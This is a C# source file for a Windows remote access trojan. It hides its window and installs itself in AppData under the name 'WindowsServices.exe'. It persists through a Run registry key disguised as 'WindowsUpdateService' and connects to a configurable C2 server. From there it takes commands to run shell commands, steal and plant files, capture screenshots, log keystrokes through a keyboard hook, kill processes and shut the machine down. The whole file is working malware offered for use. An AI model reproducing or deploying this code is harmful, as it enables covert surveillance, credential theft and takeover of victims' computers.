using Microsoft.Win32;
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Drawing;
using System.Drawing.Imaging;
using System.Windows.Forms;

namespace RemoteAccessTool
{
    class Program
    {
        private static string serverIP = "192.168.0.103"; // Change to your C2 server
        private static int serverPort = 4444;
        private static string installPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WindowsServices.exe");
        private static string registryKey = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
        private static string registryValue = "WindowsUpdateService";
        private static byte[] encryptionKey = new byte[] { 0x01, 0x23, 0x45, 0x67, 0x89, 0xAB, 0xCD, 0xEF };
        private static bool keyloggerRunning = false;
        private static IntPtr _hookID;
        private static string keylogPath = Path.Combine(Path.GetTempPath(), "keylog.txt");
        private static LowLevelKeyboardProc _proc = HookCallback;

        static void Main()
        {
            HideWindow();

            if (!IsInstalled())
            {
                InstallPersistence();
                return;
            }

            while (true)
            {
                try
                {
                    ConnectToServer();
                    Thread.Sleep(5000);
                }
                catch
                {
                    Thread.Sleep(30000);
                }
            }
        }

        private static void HideWindow()
        {
            IntPtr hWnd = Process.GetCurrentProcess().MainWindowHandle;
            if (hWnd != IntPtr.Zero)
            {
                ShowWindow(hWnd, 0);
            }
        }

        private static bool IsInstalled()
        {
            return File.Exists(installPath);
        }

        private static void InstallPersistence()
        {
            try
            {
                File.Copy(Process.GetCurrentProcess().MainModule.FileName, installPath);
                RegistryKey key = Registry.CurrentUser.OpenSubKey(registryKey, true);
                key.SetValue(registryValue, installPath);
                key.Close();
                Process.Start(installPath);
                Environment.Exit(0);
            }
            catch { }
        }

        private static void ConnectToServer()
        {
            using (TcpClient client = new TcpClient())
            {
                client.Connect(serverIP, serverPort);
                using (NetworkStream stream = client.GetStream())
                {
                    SendSystemInfo(stream);
                    byte[] buffer = new byte[4096];
                    int bytesRead;

                    while ((bytesRead = stream.Read(buffer, 0, buffer.Length)) > 0)
                    {
                        string command = DecryptData(buffer, bytesRead);
                        string result = ExecuteCommand(command);
                        byte[] response = EncryptData(result);
                        stream.Write(response, 0, response.Length);
                    }
                }
            }
        }

        private static void SendSystemInfo(NetworkStream stream)
        {
            StringBuilder info = new StringBuilder();
            info.AppendLine("[SYSTEM_INFO]");
            info.AppendLine($"Computer: {Environment.MachineName}");
            info.AppendLine($"User: {Environment.UserName}");
            info.AppendLine($"OS: {Environment.OSVersion}");
            info.AppendLine($"Domain: {Environment.UserDomainName}");
            info.AppendLine($"Path: {Environment.CurrentDirectory}");
            info.AppendLine($"Process ID: {Process.GetCurrentProcess().Id}");

            byte[] data = EncryptData(info.ToString());
            stream.Write(data, 0, data.Length);
        }

        private static string ExecuteCommand(string command)
        {
            string[] parts = command.Split(' ');
            string cmd = parts[0].ToUpper();

            switch (cmd)
            {
                case "SHELL":
                    return ExecuteShellCommand(command.Substring(6));

                case "DOWNLOAD":
                    return ReadFile(parts[1]);

                case "UPLOAD":
                    return WriteFile(parts[1], command.Substring(parts[0].Length + parts[1].Length + 2));

                case "DELETE":
                    return DeleteFile(parts[1]);

                case "PROCESS_LIST":
                    return GetProcessList();

                case "KILL":
                    return KillProcess(int.Parse(parts[1]));

                case "SCREENSHOT":
                    return TakeScreenshot();

                case "KEYLOG_START":
                    return StartKeylogger();

                case "KEYLOG_STOP":
                    return StopKeylogger();

                case "KEYLOG_READ":
                    return ReadKeylog();

                case "PERSISTENCE":
                    InstallPersistence();
                    return "Persistence installed";

                case "UNINSTALL":
                    return Uninstall();

                case "REBOOT":
                    Process.Start("shutdown", "/r /t 0");
                    return "System reboot initiated";

                case "SHUTDOWN":
                    Process.Start("shutdown", "/s /t 0");
                    return "System shutdown initiated";

                default:
                    return $"Unknown command: {cmd}";
            }
        }

        private static string ExecuteShellCommand(string command)
        {
            try
            {
                ProcessStartInfo procStartInfo = new ProcessStartInfo("cmd", "/c " + command)
                {
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };

                Process proc = new Process { StartInfo = procStartInfo };
                proc.Start();
                string result = proc.StandardOutput.ReadToEnd();
                string error = proc.StandardError.ReadToEnd();
                proc.WaitForExit();

                return string.IsNullOrEmpty(error) ? result : $"ERROR: {error}";
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string ReadFile(string path)
        {
            try
            {
                byte[] content = File.ReadAllBytes(path);
                return Convert.ToBase64String(content);
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string WriteFile(string path, string base64Content)
        {
            try
            {
                byte[] content = Convert.FromBase64String(base64Content);
                File.WriteAllBytes(path, content);
                return "File written successfully";
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string DeleteFile(string path)
        {
            try
            {
                File.Delete(path);
                return "File deleted successfully";
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string GetProcessList()
        {
            try
            {
                Process[] processes = Process.GetProcesses();
                StringBuilder result = new StringBuilder();

                foreach (Process process in processes)
                {
                    result.AppendLine($"{process.Id}\t{process.ProcessName}\t{process.MainWindowTitle}");
                }

                return result.ToString();
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string KillProcess(int pid)
        {
            try
            {
                Process process = Process.GetProcessById(pid);
                process.Kill();
                return $"Process {pid} killed successfully";
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string TakeScreenshot()
        {
            try
            {
                string tempPath = Path.GetTempFileName() + ".bmp";
                Rectangle bounds = Screen.PrimaryScreen.Bounds;
                using (Bitmap bitmap = new Bitmap(bounds.Width, bounds.Height))
                {
                    using (Graphics g = Graphics.FromImage(bitmap))
                    {
                        g.CopyFromScreen(new Point(0, 0), Point.Empty, bounds.Size);
                    }
                    bitmap.Save(tempPath, ImageFormat.Bmp);
                }
                byte[] imageBytes = File.ReadAllBytes(tempPath);
                string base64Image = Convert.ToBase64String(imageBytes);
                File.Delete(tempPath);
                return base64Image;
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string StartKeylogger()
        {
            try
            {
                _hookID = SetHook(_proc);
                keyloggerRunning = true;
                return "Keylogger started";
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string StopKeylogger()
        {
            try
            {
                UnhookWindowsHookEx(_hookID);
                keyloggerRunning = false;
                return "Keylogger stopped";
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string ReadKeylog()
        {
            try
            {
                if (!File.Exists(keylogPath))
                {
                    return "No keylog file found";
                }
                return File.ReadAllText(keylogPath);
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }

        private static string Uninstall()
        {
            try
            {
                RegistryKey key = Registry.CurrentUser.OpenSubKey(registryKey, true);
                key.DeleteValue(registryValue);
                key.Close();
                File.Delete(installPath);
                return "Backdoor uninstalled successfully";
            }
            catch (Exception ex)
            {
                return $"ERROR: {ex.Message}";
            }
        }
        // Encrypt data before sending to server
        private static byte[] EncryptData(string data)
        {
            try
            {
                using (DES des = DES.Create())
                {
                    // তোমার ডিফাইন করা encryptionKey ব্যবহার করা হচ্ছে
                    des.Key = encryptionKey;
                    des.IV = encryptionKey;

                    byte[] dataBytes = Encoding.UTF8.GetBytes(data);

                    using (MemoryStream ms = new MemoryStream())
                    {
                        using (CryptoStream cs = new CryptoStream(ms, des.CreateEncryptor(), CryptoStreamMode.Write))
                        {
                            cs.Write(dataBytes, 0, dataBytes.Length);
                            cs.FlushFinalBlock();
                            return ms.ToArray();
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                // এনক্রিপশন ফেইল করলে এরর মেসেজ পাঠাবে (টেস্টিং সুবিধার জন্য)
                return Encoding.UTF8.GetBytes("ENCRYPTION_ERROR: " + ex.Message);
            }
        }

        // Decrypt data received from server
        private static string DecryptData(byte[] data, int length)
        {
            try
            {
                using (DES des = DES.Create())
                {
                    des.Key = encryptionKey;
                    des.IV = encryptionKey;

                    using (MemoryStream ms = new MemoryStream(data, 0, length))
                    {
                        using (CryptoStream cs = new CryptoStream(ms, des.CreateDecryptor(), CryptoStreamMode.Read))
                        {
                            using (StreamReader sr = new StreamReader(cs))
                            {
                                return sr.ReadToEnd();
                            }
                        }
                    }
                }
            }
            catch
            {
                return Encoding.UTF8.GetString(data, 0, length); // Fallback to plain text
            }
        }

        // --- Keyboard Hooking / Keylogger Implementation ---

        private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

        private static IntPtr SetHook(LowLevelKeyboardProc proc)
        {
            using (Process curProcess = Process.GetCurrentProcess())
            using (ProcessModule curModule = curProcess.MainModule)
            {
                return SetWindowsHookEx(13, proc, GetModuleHandle(curModule.ModuleName), 0);
            }
        }

        private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
        {
            if (nCode >= 0 && wParam == (IntPtr)0x0100) // 0x0100 = WM_KEYDOWN
            {
                int vkCode = Marshal.ReadInt32(lParam);
                string key = ((System.Windows.Forms.Keys)vkCode).ToString();

                try
                {
                    File.AppendAllText(keylogPath, key + " ");
                }
                catch { }
            }
            return CallNextHookEx(_hookID, nCode, wParam, lParam);
        }

        // --- Windows API Imports (DllImport) ---

        [DllImport("user32.dll")]
        static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        [return: MarshalAs(UnmanagedType.Bool)]
        private static extern bool UnhookWindowsHookEx(IntPtr hhk);

        [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        private static extern IntPtr GetModuleHandle(string lpModuleName);
    }
}